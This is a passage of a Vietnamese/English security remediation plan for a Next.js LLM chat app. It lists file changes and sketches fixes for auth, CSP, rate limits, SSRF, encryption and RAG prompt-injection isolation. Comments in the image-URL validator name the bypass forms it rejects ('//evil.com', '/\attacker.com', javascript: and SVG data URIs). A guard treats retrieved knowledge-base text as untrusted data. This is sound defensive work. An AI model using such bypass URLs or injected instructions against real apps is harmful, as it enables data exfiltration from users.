- [NEW] `src/lib/utils/requestBody.ts` — Helper `readBoundedJsonBody(req, maxBytes)` áp dụng trần byte trên luồng thực tế (`D1-F04`).
- [NEW] `src/lib/utils/requestBody.test.ts` — Co-located tests (chunked stream vượt trần hủy reader, JSON lỗi -> 400, ranh giới `maxBytes`).
- [NEW] `src/lib/utils/promptSanitization.ts` — Helper thuần `escapeXmlText`, `escapeXmlAttribute`, `neutralizeClosingXmlTag`, `stripControlChars` (`D2-F01`, `D2-F04`, `D2-F05`, `D2-F07`).
- [NEW] `src/lib/utils/promptSanitization.test.ts` — Co-located unit & negative tests.
- [NEW] `src/app/components/SafeMarkdownImage.tsx` — Component ảnh Markdown chặn auto-fetch host ngoài, hiển thị liên kết mở an toàn hoặc nhãn chặn song ngữ VI/EN (`D2-F03`).
- [NEW] `src/app/components/SafeMarkdownImage.test.tsx` — Co-located tests cho `SafeMarkdownImage`.
- [NEW] `supabase/migrations/20261230133000_rag_rpc_user_ownership.sql` — Migration thêm `p_user_id TEXT` & join `public.projects` cho `match_project_knowledge` và `get_project_storage_bytes` (`D2-F06`).
- [NEW] `src/app/api/conversations/auth.test.ts` — Co-located tests cho `requireUser()` ủy quyền `requireApprovedUser()` (`D1-F01`).
- [NEW] `src/app/api/messages/[id]/favorite/route.test.ts` — Co-located tests (`401`, `403`, `429`, happy path) cho `PATCH /api/messages/[id]/favorite` (`D1-F01`, `D1-F03`).
- [NEW] `src/app/api/messages/[id]/tag/route.test.ts` — Co-located tests (`401`, `403`, `429`, `400` malformed JSON, `413` oversized, happy path) cho `PATCH /api/messages/[id]/tag` (`D1-F01`, `D1-F03`, `D1-F04`).
- [NEW] `src/app/features/novelcrafter/components/WorkshopMessageMarkdown.test.tsx` — Co-located tests xác minh chặn ảnh ngoài và sanitize link trong Workshop (`D2-F03`, `D2-F09`).

#### Tệp chỉnh sửa (`[MODIFY]`)

**Cấu hình, Proxy, Layout, Auth, Encryption, SSRF & API Routes (Mảng 1):**

- [MODIFY] `next.config.ts` — Thêm `poweredByHeader: false`, gỡ `Content-Security-Policy` khỏi `/:path*`, thêm rule `/api/:path*` dùng `API_CSP_HEADER`, tinh gọn `images.remotePatterns` (`D1-F02`, `D1-F06`).
- [MODIFY] `src/app/layout.tsx` — Chuyển `RootLayout` thành `async`, đọc `x-nonce` từ `await headers()`, gắn `nonce` vào `<script>` bootstrap và truyền xuống `<Providers nonce={nonce}>` (`D1-F02`).
- [MODIFY] `src/app/features/layout/providers.tsx` — Nhận `nonce?: string` và truyền vào `<ThemeProvider nonce={nonce} ...>` (`D1-F02`).
- [MODIFY] `src/lib/features/auth/auth.ts` — Export `resolveTrustHost()` và thay `trustHost: true` (`D1-F06`).
- [MODIFY] `src/lib/utils/envValidation.ts` — Chấp nhận biến môi trường tùy chọn `AUTH_TRUST_HOST` (`D1-F06`).
- [MODIFY] `src/app/api/conversations/auth.ts` — Ủy quyền `requireUser()` trực tiếp cho `requireApprovedUser()` (`D1-F01`).
- [MODIFY] `src/app/features/chat/hooks/useConversation.ts` — Thêm tham số tùy chọn `enabled = true` và tắt SWR retry trên HTTP `401/403` (`D1-F01`).
- [MODIFY] `src/app/features/chat/components/ChatApp.tsx` — Truyền `useConversation(isAuthed && !isPendingAccess)` (`D1-F01`).
- [MODIFY] `src/app/api/conversations/route.ts` — Gắn `consumeRateLimit()` cho `GET`, `POST`, `PATCH`, `DELETE`, `PUT` (`D1-F03`).
- [MODIFY] `src/app/api/conversations/[id]/branch/route.ts` — Gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/files/route.ts` — Gắn `consumeRateLimit()` cho `GET`, `DELETE` (`D1-F03`).
- [MODIFY] `src/app/api/files/[id]/url/route.ts` — Gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/files/upload/route.ts` — Gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/messages/[id]/route.ts` — Gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/messages/[id]/favorite/route.ts` — Gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/messages/[id]/tag/route.ts` — Gắn `consumeRateLimit()` và thay `req.json()` bằng `readBoundedJsonBody()` (`D1-F03`, `D1-F04`).
- [MODIFY] `src/app/api/gallery/route.ts` — Thay `auth()` bằng `requireApprovedUser()` và gắn `consumeRateLimit()` (`D1-F01`, `D1-F03`).
- [MODIFY] `src/app/api/gallery/[id]/route.ts` — Thay `auth()` bằng `requireApprovedUser()` ở `GET`/`DELETE` và gắn `consumeRateLimit()` cho `DELETE` (`D1-F01`, `D1-F03`).
- [MODIFY] `src/app/api/image-studio/svg/[messageId]/route.ts` — Thay `auth()` bằng `requireApprovedUser()` (`D1-F01`).
- [MODIFY] `src/app/api/projects/route.ts` — Thay `auth()` bằng `requireApprovedUser()`, gắn `consumeRateLimit()`, và thay `req.json()` bằng `readBoundedJsonBody()` (`D1-F01`, `D1-F03`, `D1-F04`).
- [MODIFY] `src/app/api/local-llm/health/route.ts` — Lấy `{ userId }` từ `requireApprovedUser()` và gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/admin/stats/route.ts` — Lấy `{ userId }` từ `requireAdminUser()` và gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/admin/audit-log/route.ts` — Lấy `{ userId }` từ `requireAdminUser()` và gắn `consumeRateLimit()` (`D1-F03`).
- [MODIFY] `src/app/api/chat-stream/chatStreamHelpers.ts` — Export `getMaxChatStreamPayloadSize()` dùng chung (`D1-F04`).
- [MODIFY] `src/app/api/chat-stream/route.ts` — Tái sử dụng `getMaxChatStreamPayloadSize()` giữ nguyên fast-reject `Content-Length` (`D1-F04`).
- [MODIFY] `src/lib/core/encryption.ts` — Siết `decryptEncryptedText()` bắt buộc `isGcmEncryptedText()` (`D1-F05`).
- [MODIFY] `src/lib/features/byok/byokVault.server.ts` — Chuyển sang `decryptEncryptedText(parseEncryptedText(...))` (`D1-F05`).
- [MODIFY] `src/lib/features/novelcrafter/codexEncryption.server.ts` — Chuyển sang `decryptEncryptedText(parseEncryptedText(...))` (`D1-F05`).
- [MODIFY] `src/lib/features/novelcrafter/promptStudioPersistence.server.ts` — Chuyển sang `decryptEncryptedText(parseEncryptedText(...))` (`D1-F05`).
- [MODIFY] `src/lib/features/novelcrafter/trashPersistence.server.ts` — Chuyển sang `decryptEncryptedText(parseEncryptedText(...))` (`D1-F05`).
- [MODIFY] `src/lib/features/gems/gems.ts` — Thay `.or()` bằng 2 truy vấn `.eq()` song song, xóa `sanitizeOrFilterValue` (`D1-F07`).
- [MODIFY] `src/lib/core/ssrfGuard.server.ts` — Export `fetchPinnedHttpsGet()` dùng `createPinnedLookup` + TLS SNI + `rejectUnauthorized: true` + byte cap (`D1-F07`).
- [MODIFY] `src/lib/features/chat/googleDocsResolver.server.ts` — Chuyển từ `validateSafeUrl` + `fetch` sang `resolveSafeUrl` + `fetchPinnedHttpsGet` (`D1-F07`).

**AI/LLM, RAG, Markdown, Tools & Database Types (Mảng 2):**

- [MODIFY] `src/lib/features/projects/ragContext.server.ts` — Escape delimiter/XML, thêm `RAG_UNTRUSTED_DATA_GUARD` và `RAG_EMPTY_HIT_NOTICE`, thay `injectRAGIntoSystemPrompt` bằng `applyRAGContext()` (`D2-F01`, `D2-F10`).
- [MODIFY] `src/app/api/chat-stream/chatStreamCore.ts` — Dùng `readBoundedJsonBody` (`D1-F04`) và gọi `applyRAGContext()` đưa chunk RAG vào `user` context part trước `resolveGoogleWorkspaceLinks` (`D2-F01`, `D2-F10`).
- [MODIFY] `src/lib/features/projects/ragReranker.server.ts` — Escape XML (`escapeXmlText`, `escapeXmlAttribute`) cho `truncatedQuery`, `chunk.filename`, `preview` (`D2-F04`).
- [MODIFY] `src/lib/features/projects/knowledge.server.ts` — Truyền `p_user_id: userId` vào `supabase.rpc("match_project_knowledge", ...)` (`D2-F06`).
- [MODIFY] `src/app/api/chat-stream/attachmentProcessor.ts` — Escape `<<<ATTACHMENT_DATA_(?:START|END)>>>` và lọc tên tệp (`D2-F05`).
- [MODIFY] `src/app/api/chat-stream/tools/chatToolTypes.ts` — Export `MAX_TOOL_CALLS_PER_ROUND = 8 as const` (`D2-F08`).
- [MODIFY] `src/app/api/chat-stream/streaming/anthropic-stream.ts` — Khóa `web_fetch_20250910` theo `enableWebSearch && WEB_SEARCH_AVAILABLE` (`D2-F02`) và áp dụng trần `MAX_TOOL_CALLS_PER_ROUND` (`D2-F08`).
- [MODIFY] `src/app/api/chat-stream/streaming/gemini-stream.ts` — Áp dụng trần `MAX_TOOL_CALLS_PER_ROUND` an toàn giao thức (`D2-F08`).
- [MODIFY] `src/app/api/chat-stream/streaming/openuncensored-stream.ts` — Áp dụng trần `MAX_TOOL_CALLS_PER_ROUND` an toàn giao thức (`D2-F08`).
- [MODIFY] `src/app/api/chat-stream/streaming/venice-stream.ts` — Áp dụng trần `MAX_TOOL_CALLS_PER_ROUND` an toàn giao thức (`D2-F08`).
- [MODIFY] `src/lib/utils/xssProtection.ts` — Export `isAllowedMarkdownImageUrl()` và `DEFAULT_ALLOWED_MARKDOWN_IMAGE_ORIGINS` (`D2-F03`).
- [MODIFY] `src/app/features/chat/components/BubbleMarkdown.tsx` — Override `img: SafeMarkdownImage` (`D2-F03`) và bọc `href={sanitizeUrl(href)}` (`D2-F09`).
- [MODIFY] `src/app/features/novelcrafter/components/WorkshopMessageMarkdown.tsx` — Override `img: SafeMarkdownImage` (`D2-F03`) và `a` bọc `sanitizeUrl(href)` (`D2-F09`).
- [MODIFY] `src/lib/utils/translations/vi.ts` — Thêm `markdownExternalImageBlocked`, `markdownOpenExternalImage` (`D2-F03`).
- [MODIFY] `src/lib/utils/translations/en.ts` — Thêm `markdownExternalImageBlocked`, `markdownOpenExternalImage` (`D2-F03`).
- [MODIFY] `src/lib/core/systemPromptBudget.ts` — Vô hiệu hóa thẻ đóng literal `</task_instructions>` / `</style_preferences>` (`D2-F07`).
- [MODIFY] `src/lib/features/novelcrafter/promptBuilder.ts` — Vô hiệu hóa thẻ đóng literal `</task_instructions>` / `</style_preferences>` (`D2-F07`).
- [MODIFY] `src/lib/features/personas/prompt-builder.ts` — Vô hiệu hóa thẻ đóng literal trong `userContext` / `customInstructions` (`D2-F07`).
- [MODIFY] `scripts/verify-rls-negative-probe.ts` — Bổ sung `p_user_id` cho probe `match_project_knowledge` và `get_project_storage_bytes` (`D2-F06`).
- [MODIFY] `src/types/database.types.ts` — Cập nhật lại bằng `npm run db:types` sau khi apply migration (`D2-F06`).

**Kiểm thử co-located hiện hữu (`[MODIFY]`):**

- [MODIFY] `src/lib/config/securityHeaders.test.ts`
- [MODIFY] `src/lib/features/auth/auth.test.ts`
- [MODIFY] `src/lib/utils/envValidation.test.ts`
- [MODIFY] `src/app/api/chat-stream/chatStreamHelpers.test.ts`
- [MODIFY] `src/app/features/chat/hooks/useConversation.test.ts`
- [MODIFY] `src/app/api/conversations/route.test.ts`
- [MODIFY] `src/app/api/conversations/[id]/branch/route.test.ts`
- [MODIFY] `src/app/api/files/route.test.ts`
- [MODIFY] `src/app/api/files/[id]/url/route.test.ts`
- [MODIFY] `src/app/api/files/upload/route.test.ts`
- [MODIFY] `src/app/api/messages/[id]/route.test.ts`
- [MODIFY] `src/app/api/gallery/route.test.ts`
- [MODIFY] `src/app/api/gallery/[id]/route.test.ts`
- [MODIFY] `src/app/api/image-studio/svg/[messageId]/route.test.ts`
- [MODIFY] `src/app/api/projects/route.test.ts`
- [MODIFY] `src/app/api/local-llm/health/route.test.ts`
- [MODIFY] `src/app/api/admin/stats/route.test.ts`
- [MODIFY] `src/app/api/admin/audit-log/route.test.ts`
- [MODIFY] `src/app/api/chat-stream/chatStreamCore.test.ts`
- [MODIFY] `src/lib/core/encryption.test.ts`
- [MODIFY] `src/lib/features/byok/byokVault.server.test.ts`
- [MODIFY] `src/lib/features/novelcrafter/codexEncryption.server.test.ts`
- [MODIFY] `src/lib/features/novelcrafter/promptStudioPersistence.server.test.ts`
- [MODIFY] `src/lib/features/novelcrafter/trashPersistence.server.test.ts`
- [MODIFY] `src/lib/features/gems/gems.test.ts`
- [MODIFY] `src/lib/core/ssrfGuard.server.test.ts`
- [MODIFY] `src/lib/features/chat/googleDocsResolver.server.test.ts`
- [MODIFY] `src/lib/features/projects/ragContext.server.test.ts`
- [MODIFY] `src/lib/features/projects/ragReranker.server.test.ts`
- [MODIFY] `src/lib/features/projects/knowledge.server.test.ts`
- [MODIFY] `src/app/api/chat-stream/attachmentProcessor.test.ts`
- [MODIFY] `src/app/api/chat-stream/streaming/anthropic-stream.test.ts`
- [MODIFY] `src/app/api/chat-stream/streaming/gemini-stream.test.ts`
- [MODIFY] `src/app/api/chat-stream/streaming/openuncensored-stream.test.ts`
- [MODIFY] `src/app/api/chat-stream/streaming/venice-stream.test.ts`
- [MODIFY] `src/lib/utils/xssProtection.test.ts`
- [MODIFY] `src/lib/utils/xssProtection.property.test.ts`
- [MODIFY] `src/app/features/chat/components/BubbleMarkdown.test.tsx`
- [MODIFY] `src/lib/core/systemPromptBudget.test.ts`
- [MODIFY] `src/lib/features/novelcrafter/promptBuilder.test.ts`
- [MODIFY] `src/lib/features/personas/prompt-builder.test.ts`

**Tài liệu sống (`[MODIFY]`):**

- [MODIFY] `docs/database-schema.md` — Cập nhật chữ ký `match_project_knowledge` (5 tham số) và `get_project_storage_bytes` (2 tham số).
- [MODIFY] `docs/security.md` — Cập nhật bảng khóa RPC và chính sách CSP nonce / `requireApprovedUser`.
- [MODIFY] `docs/CHANGELOG.md` — Ghi nhận đợt vá Audit Mảng 1 & Mảng 2 (giữ `< 35,000` bytes).

---

### 6. Caller-First Design Sketch

#### 6.1 Auth Unification & SWR Pending-Access Guard (`D1-F01`)

```typescript
// src/app/api/conversations/auth.ts
export async function requireUser(_req: NextRequest): Promise<RequireUserResponse> {
  try {
    const user = await requireApprovedUser();
    return {
      ok: true,
      userId: user.userId,
      session: { user: { email: user.userId, rank: user.rank } } as unknown,
    };
  } catch (err: unknown) {
    if (err instanceof AppError) {
      return { ok: false, response: errorFromAppError(err) };
    }
    return { ok: false, response: error("Unauthorized", 401) };
  }
}

// src/app/features/chat/hooks/useConversation.ts
export function useConversation(enabled: boolean = true): UseConversationReturn {
  // useSWR(enabled ? "/api/conversations" : null, fetcher, {
  //   dedupingInterval: 3000, revalidateOnFocus: false, revalidateOnReconnect: false,
  //   shouldRetryOnError: (err) => !(err instanceof ConversationFetchError && (err.status === 401 || err.status === 403)),
  // })
}
```

#### 6.2 Strict Nonce CSP & Next.js 16 Proxy (`D1-F02` & `D1-F06`)

```typescript
// src/lib/config/csp.ts
export const API_CSP_HEADER = "default-src 'none'; frame-ancestors 'none'";
export const DEFAULT_SUPABASE_IMAGE_ORIGIN = "https://otqhztwogsvsfeuwhrom.supabase.co";
export const GOOGLE_AVATAR_IMAGE_HOST = "https://*.googleusercontent.com";

export function generateCspNonce(): string {
  return crypto.randomBytes(16).toString("base64");
}

export function buildPageCspHeader(options: {
  nonce: string;
  isDev: boolean;
  supabaseUrl?: string;
}): string {
  // Parse validated Supabase origin from options.supabaseUrl (strictly https: in production; http:/https: in dev)
  // and append it to BOTH img-src and connect-src when distinct from existing allowlisted hosts.
  // - default-src 'self'
  // - script-src 'self' 'nonce-${nonce}' 'strict-dynamic' (+ 'unsafe-eval' ONLY when isDev)
  //   (If WP-02 production probe shows Chromium blocks AudioWorklet under 'strict-dynamic',
  //    drop 'strict-dynamic' to `script-src 'self' 'nonce-${nonce}'` — NEVER re-add 'unsafe-inline'.)
  // - worker-src 'self'
  // - style-src 'self' 'unsafe-inline'
  // - img-src 'self' data: blob: https://otqhztwogsvsfeuwhrom.supabase.co https://*.googleusercontent.com (+ validated supabaseOrigin)
  // - font-src 'self' data:
  // - connect-src 'self' https://*.supabase.co https://*.googleapis.com https://*.google.com wss://generativelanguage.googleapis.com (+ validated supabaseOrigin; + ws: wss: in dev)
  // - frame-ancestors 'self'; object-src 'none'; base-uri 'none'; form-action 'self'
}
```

```typescript
// src/proxy.ts
export function proxy(request: NextRequest): NextResponse {
  const nonce = generateCspNonce();
  const cspHeader = buildPageCspHeader({
    nonce,
    isDev: process.env.NODE_ENV !== "production",
    supabaseUrl: process.env.NEXT_PUBLIC_SUPABASE_URL,
  });
  const requestHeaders = new Headers(request.headers);
  requestHeaders.set("x-nonce", nonce);
  requestHeaders.set("Content-Security-Policy", cspHeader);
  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set("Content-Security-Policy", cspHeader);
  return response;
}

// Explicitly exclude /api (covered by next.config.ts API_CSP_HEADER) and static internals.
// Deliberately DO NOT add `missing` prefetch header filters so `GET /` with `Purpose: prefetch`
// or `Next-Router-Prefetch: 1` can never bypass CSP and return zero-CSP HTML.
export const config = {
  matcher: ["/((?!api(?:/|$)|_next/static|_next/image|favicon\\.ico).*)"],
};
```

```typescript
// src/lib/features/auth/auth.ts
export function resolveTrustHost(env: NodeJS.ProcessEnv = process.env): boolean {
  return env.AUTH_TRUST_HOST === "true" || Boolean(env.VERCEL) || env.NODE_ENV !== "production";
}
```

#### 6.3 Per-Route Rate Limit Matrix (`D1-F03`)

Tất cả kiểm tra rate limit chạy **sau** `requireApprovedUser()` / `requireAdminUser()` / `requireUser()` và trả `rateLimitError(..., rl.retryAfterSeconds)` (`429` + `Retry-After`). Mỗi mức ngưỡng giới hạn dùng **khóa riêng biệt** (`rl:<key>` trong `src/lib/core/rateLimit.ts:46-66`) để loại bỏ hoàn toàn hiện tượng khóa oan chéo phương thức:

| Endpoint                                   | Key                              | Limit / Window |
| :----------------------------------------- | :------------------------------- | :------------: |
| `POST /api/files/upload`                   | `files-upload:${userId}`         |   `20 / 60s`   |
| `GET /api/conversations`                   | `conversations-get:${userId}`    |  `120 / 60s`   |
| `POST` / `DELETE /api/conversations`       | `conversations-mutate:${userId}` |   `30 / 60s`   |
| `PATCH /api/conversations`                 | `conversations-patch:${userId}`  |   `60 / 60s`   |
| `PUT /api/conversations`                   | `conversations-put:${userId}`    |   `60 / 60s`   |
| `POST /api/conversations/[id]/branch`      | `conversations-branch:${userId}` |   `15 / 60s`   |
| `GET /api/projects`                        | `projects-read:${userId}`        |   `60 / 60s`   |
| `POST /api/projects`                       | `projects-write:${userId}`       |   `20 / 60s`   |
| `GET /api/gallery`                         | `gallery-list:${userId}`         |   `60 / 60s`   |
| `DELETE /api/gallery/[id]`                 | `gallery-delete:${userId}`       |   `30 / 60s`   |
| `GET /api/files`                           | `files-read:${userId}`           |   `60 / 60s`   |
| `DELETE /api/files`                        | `files-write:${userId}`          |   `30 / 60s`   |
| `GET /api/files/[id]/url`                  | `files-url:${userId}`            |   `60 / 60s`   |
| `DELETE /api/messages/[id]`                | `messages-delete:${userId}`      |   `30 / 60s`   |
| `PATCH /api/messages/[id]/favorite`, `tag` | `messages-meta:${userId}`        |   `60 / 60s`   |
| `GET /api/local-llm/health`                | `local-llm-health:${userId}`     |   `60 / 60s`   |
| `GET /api/admin/stats`                     | `admin-stats:${userId}`          |   `20 / 60s`   |
| `GET /api/admin/audit-log`                 | `admin-audit-log:${userId}`      |   `60 / 60s`   |

#### 6.4 Streaming Byte-Capped JSON Reader (`D1-F04`)

```typescript
// src/lib/utils/requestBody.ts
export async function readBoundedJsonBody(req: Request, maxBytes: number): Promise<unknown>;
// 1. Pre-check Content-Length: parse Number(rawCl); ignore NaN / <= 0 values;
//    if Number.isFinite(cl) && cl > maxBytes -> throw AppError("Payload too large", 413, "PAYLOAD_TOO_LARGE").
// 2. If req.body is ReadableStream: read via getReader() into `chunks: Uint8Array[]`, accumulate `totalBytes += chunk.byteLength`;
//    on totalBytes > maxBytes -> await reader.cancel(); throw AppError(..., 413, "PAYLOAD_TOO_LARGE");
//    always reader.releaseLock() in finally;
//    after stream finishes, decode ONCE via `Buffer.concat(chunks, totalBytes).toString("utf8")`
//    so multibyte UTF-8 characters (Vietnamese/emoji) split across chunk boundaries never corrupt.
// 3. Fallback when req.body === null: read await req.text(), check Buffer.byteLength(raw, "utf8") > maxBytes -> 413.
// 4. Empty or JSON.parse error -> throw ValidationError("Invalid JSON body") (400).
```

#### 6.5 Strict GCM Decryption & DNS-Pinned Google Docs Fetch (`D1-F05`, `D1-F07`)

```typescript
// src/lib/core/encryption.ts
export function decryptEncryptedText(ciphertext: EncryptedText): string {
  if (typeof window !== "undefined") {
    throw new Error("decryptEncryptedText must only be called on server-side");
  }
  const validated = parseEncryptedText(ciphertext);
  if (!isGcmEncryptedText(validated)) {
    throw new ValidationError("Strict AES-256-GCM ciphertext (iv:authTag:ciphertext) required");
  }
  return decryptText(validated);
}

// src/lib/core/ssrfGuard.server.ts
export type PinnedHttpsGetResult =
  | {
      ok: true;
      status: number;
      location: string;
      contentType: string;
      contentDisposition: string;
      bytes: Buffer;
    }
  | { ok: false; kind: "too_large" | "aborted" | "error"; status?: number };

export async function fetchPinnedHttpsGet(
  resolved: ResolvedSafeUrl,
  options: { maxBytes: number; signal: AbortSignal }
): Promise<PinnedHttpsGetResult>;
// Strict transport contract:
// 1. Reject immediately (`{ ok: false, kind: "error" }`) if `resolved.url.protocol !== "https:"`.
// 2. Open `https.request({ protocol: "https:", hostname, port, path, method: "GET",
//    headers: { Host: parsedUrl.host, "Accept-Encoding": "identity" },
//    lookup: createPinnedLookup(resolved.address, resolved.family),
//    rejectUnauthorized: true, servername: getTlsServername(resolved.url) })`.
// 3. Non-2xx (`status < 200 || status >= 300`, including 3xx redirects & 401/403/404/400):
//    call `res.destroy()` immediately without reading body and return
//    `{ ok: true, status, location, contentType, contentDisposition, bytes: Buffer.alloc(0) }`
//    so redirect/error pages are never misclassified as `too_large`.
// 4. Fail-closed compression guard on 2xx: if `content-encoding` header is present and
//    normalized value !== "" && !== "identity" -> call `res.destroy()` and return `{ ok: false, kind: "error", status }`
//    so parsers never ingest raw gzip/br bytes.
// 5. On 2xx body: pre-check positive Content-Length > maxBytes -> `res.destroy()` + `{ ok: false, kind: "too_large", status }`;
//    stream chunks accumulating totalBytes, destroying immediately on > maxBytes (`too_large`) or abort (`aborted`).
// 6. Always remove `signal` abort listener in all settle paths (resolve/error/abort) so no listener or socket leaks.
```

#### 6.6 RAG Isolation, Empty-Hit Grounding, Markdown Image Whitelist & Tool Cap (`D2-F01..D2-F10`)

```typescript
// src/lib/utils/promptSanitization.ts
export function stripControlChars(text: string): string;
export function escapeXmlText(text: string): string;
export function escapeXmlAttribute(text: string): string;
export function neutralizeClosingXmlTag(text: string, tagName: string): string;

// src/lib/features/projects/ragContext.server.ts
export const RAG_DATA_START = "<<<KNOWLEDGE_BASE_DATA_START>>>";
export const RAG_DATA_END = "<<<KNOWLEDGE_BASE_DATA_END>>>";
export const RAG_UNTRUSTED_DATA_GUARD = "...";
export const RAG_EMPTY_HIT_NOTICE = "...";

// formatKnowledgeChunks(): escapes BOTH `<<<KNOWLEDGE_BASE_DATA_(?:START|END)>>>`,
// legacy `[KNOWLEDGE BASE CONTEXT]` / `[END KNOWLEDGE BASE CONTEXT]` (case-insensitive),
// and XML angle brackets/quotes in BOTH `r.filename` and `r.content`.
export function applyRAGContext(
  sysPrompt: string,
  contents: Array<{ role: string; parts: unknown[] }>,
  ragContext: RAGContext
): { sysPrompt: string; contents: Array<{ role: string; parts: unknown[] }> };
// - !ragContext.ragEnabled -> unchanged
// - ragContext.ragEnabled && ragContext.contextChunks -> append RAG_UNTRUSTED_DATA_GUARD to sysPrompt,
//   prepend { text: ragContext.contextChunks } to last role:"user" entry in contents (never into sysPrompt!)
// - ragContext.ragEnabled && !ragContext.contextChunks -> append RAG_EMPTY_HIT_NOTICE to sysPrompt (D2-F10)

// Exact pipeline order in src/app/api/chat-stream/chatStreamCore.ts:346-386,794-805:
// 1. buildSystemPrompt() ALWAYS returns `{ sysPrompt, gemLoadError, ragSources, ragContext }`
//    even when `ragContext.ragEnabled && ragContext.sources.length === 0` (so D2-F10 is always reachable).
// 2. Compute `baseSysPromptForGemMeta = attachmentResult.sysPrompt` and `sysPromptWithCharts` BEFORE applyRAGContext
//    so `gemMeta.hasSystemInstruction` / `systemInstructionChars` never reflect RAG guard/notice.
// 3. Call `const ragApplied = applyRAGContext(sysPromptWithCharts, attachmentResult.contents, ragContext)`.
// 4. Compute `ragContextTokens = ragContext.contextChunks ? estimateTokens(ragContext.contextChunks) : 0`;
//    pass `ragApplied.contents` & `ragApplied.sysPrompt` into `computeStrataDocsTokenBudget(...)` (local 12K),
//    and subtract `ragContextTokens` from cloud `remainingTokensForDocs` (clamped >= 0).
// 5. Call `resolveGoogleWorkspaceLinks({ ..., contents: ragApplied.contents, sysPrompt: ragApplied.sysPrompt, remainingTokens: remainingTokensForDocs })`.

// src/lib/utils/xssProtection.ts
export function getAllowedMarkdownImageOrigins(
  extraOrigins?: readonly string[]
): ReadonlySet<string>;
// Includes DEFAULT_SUPABASE_IMAGE_ORIGIN ("https://otqhztwogsvsfeuwhrom.supabase.co"),
// validated origin parsed from process.env.NEXT_PUBLIC_SUPABASE_URL (https: in prod, http:/https: in non-prod),
// window.location.origin (browser), plus optional extraOrigins.

export function isAllowedMarkdownImageUrl(
  url: unknown,
  allowedOrigins?: readonly string[]
): boolean;
// Allows ONLY:
// 1. Safe single-slash relative path: starts with "/", does NOT start with "//", contains NO backslash ("\\")
//    and NO ASCII control chars (0x00..0x1f, 0x7f), AND satisfies
//    `new URL(trimmed, "https://vikini.invalid").origin === "https://vikini.invalid"`
//    (blocks WHATWG URL `/\attacker.com/px` backslash normalization bypass!).
// 2. Strict raster base64 `data:image/(png|jpeg|jpg|webp|gif|avif);base64,...` (blocks svg/html).
// 3. `https:` (or allowed local origin) URL whose parsed `origin` is in `getAllowedMarkdownImageOrigins(allowedOrigins)`.
// Rejects all arbitrary third-party URLs, `//evil.com`, `/\attacker.com`, `javascript:`, `data:image/svg+xml`.

// src/app/components/SafeMarkdownImage.tsx rendering contract:
// - isAllowedMarkdownImageUrl(src) -> `<img src={src} alt={alt || ""} loading="lazy" ... />`
// - Else if isValidUrl(src) -> safe click-to-open link `<a href={sanitizeUrl(src)} target="_blank" rel="noopener noreferrer">...{t("markdownOpenExternalImage")}...</a>`
// - Else (invalid/dangerous URL like javascript:, data:image/svg+xml, /\attacker.com) ->
//   non-clickable static badge `<span>{t("markdownExternalImageBlocked")}</span>` (NEVER `<a href="#">`).

// src/app/api/chat-stream/tools/chatToolTypes.ts
export const MAX_TOOL_CALLS_PER_ROUND = 8 as const;
```

```sql
-- supabase/migrations/20261230133000_rag_rpc_user_ownership.sql
BEGIN;

DROP FUNCTION IF EXISTS public.match_project_knowledge(UUID, VECTOR, DOUBLE PRECISION, INTEGER);
DROP FUNCTION IF EXISTS public.get_project_storage_bytes(UUID);

CREATE OR REPLACE FUNCTION public.match_project_knowledge(
  p_project_id UUID,
  p_user_id TEXT,
  query_embedding VECTOR(3072),
  match_threshold FLOAT DEFAULT 0.7,
  match_count INT DEFAULT 5
)
RETURNS TABLE (
  id UUID,
  document_id UUID,
  filename TEXT,
  content TEXT,
  metadata JSONB,
  similarity FLOAT
)
LANGUAGE plpgsql
SECURITY DEFINER
SET search_path = public, extensions, pg_temp
AS $$
BEGIN
  IF p_user_id IS NULL OR btrim(p_user_id) = '' THEN
    RETURN;
  END IF;

  RETURN QUERY
  SELECT
    kc.id,
    kc.document_id,
    kd.filename,
    kc.content,
    kc.metadata,
    1 - (kc.embedding <=> query_embedding) AS similarity
  FROM public.knowledge_chunks kc
  JOIN public.knowledge_documents kd ON kd.id = kc.document_id
  JOIN public.projects p ON p.id = kc.project_id
  WHERE kc.project_id = p_project_id
    AND p.user_id = p_user_id
    AND kd.status = 'ready'
    AND vector_dims(kc.embedding) = 3072
    AND 1 - (kc.embedding <=> query_embedding) > match_threshold
  ORDER BY kc.embedding <=> query_embedding
  LIMIT match_count;
END;
$$;

REVOKE ALL ON FUNCTION public.match_project_knowledge(UUID, TEXT, VECTOR(3072), DOUBLE PRECISION, INTEGER) FROM PUBLIC, anon, authenticated;
GRANT EXECUTE ON FUNCTION public.match_project_knowledge(UUID, TEXT, VECTOR(3072), DOUBLE PRECISION, INTEGER) TO service_role;

CREATE OR REPLACE FUNCTION public.get_project_storage_bytes(
  p_project_id UUID,
  p_user_id TEXT
)
RETURNS BIGINT
LANGUAGE plpgsql
SECURITY DEFINER
SET search_path = public, pg_temp
AS $$
DECLARE
  total_bytes BIGINT;
BEGIN
  IF p_user_id IS NULL OR btrim(p_user_id) = '' THEN
    RETURN 0;
  END IF;

  SELECT COALESCE(SUM(kd.size_bytes), 0) INTO total_bytes
  FROM public.knowledge_documents kd
  JOIN public.projects p ON p.id = kd.project_id
  WHERE kd.project_id = p_project_id
    AND p.user_id = p_user_id;

  RETURN COALESCE(total_bytes, 0);
END;
$$;

REVOKE ALL ON FUNCTION public.get_project_storage_bytes(UUID, TEXT) FROM PUBLIC, anon, authenticated;
GRANT EXECUTE ON FUNCTION public.get_project_storage_bytes(UUID, TEXT) TO service_role;

COMMIT;
```

---

### 7. Các Bước Thực Hiện Tuần Tự

#### Pha 1 — Các tiện ích nền thuần (Pure Utilities)

- [ ] 1. Tạo `src/lib/utils/requestBody.ts` + `src/lib/utils/requestBody.test.ts` cài đặt `readBoundedJsonBody(req, maxBytes)` (bỏ qua `Content-Length` âm/`NaN`, hủy stream sớm khi vượt ngưỡng, gom `Uint8Array[]` và giải mã 1 lần bằng `Buffer.concat(chunks).toString("utf8")`, thêm ca test ký tự UTF-8 tiếng Việt/emoji vắt ngang ranh giới chunk).
